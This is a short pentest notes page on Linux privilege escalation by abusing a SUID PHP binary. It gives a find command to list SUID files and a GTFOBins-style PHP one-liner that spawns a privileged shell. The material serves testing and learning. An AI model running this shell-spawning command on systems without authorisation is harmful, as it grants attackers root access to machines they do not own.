---
title: "SUID PHP Abuse | Linux Privilege Escalation"
description: >-
  SUID (PHP) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: id-card
layout:
  title:
    visible: true
---

# SUID PHP

## What It Is

SUID binaries execute with the privileges of their owner, often root. A vulnerable, outdated, or overly flexible SUID binary can read protected files, spawn a privileged shell, or execute attacker-controlled code. This specific page focuses on **SUID (PHP)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
find / -perm -4000 -type f 2>/dev/null
```

## Examples
Example with PHP:

Search [GTFOBins](https://gtfobins.github.io/) and filter by **php**:

<figure><img src="../../.gitbook/assets/Pasted image 20231120233643.png" alt=""><figcaption></figcaption></figure>

We get a **access** to the system:

```bash
php -r "pcntl_exec('/bin/sh', ['-p']);"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231120234051.png" alt=""><figcaption></figcaption></figure>
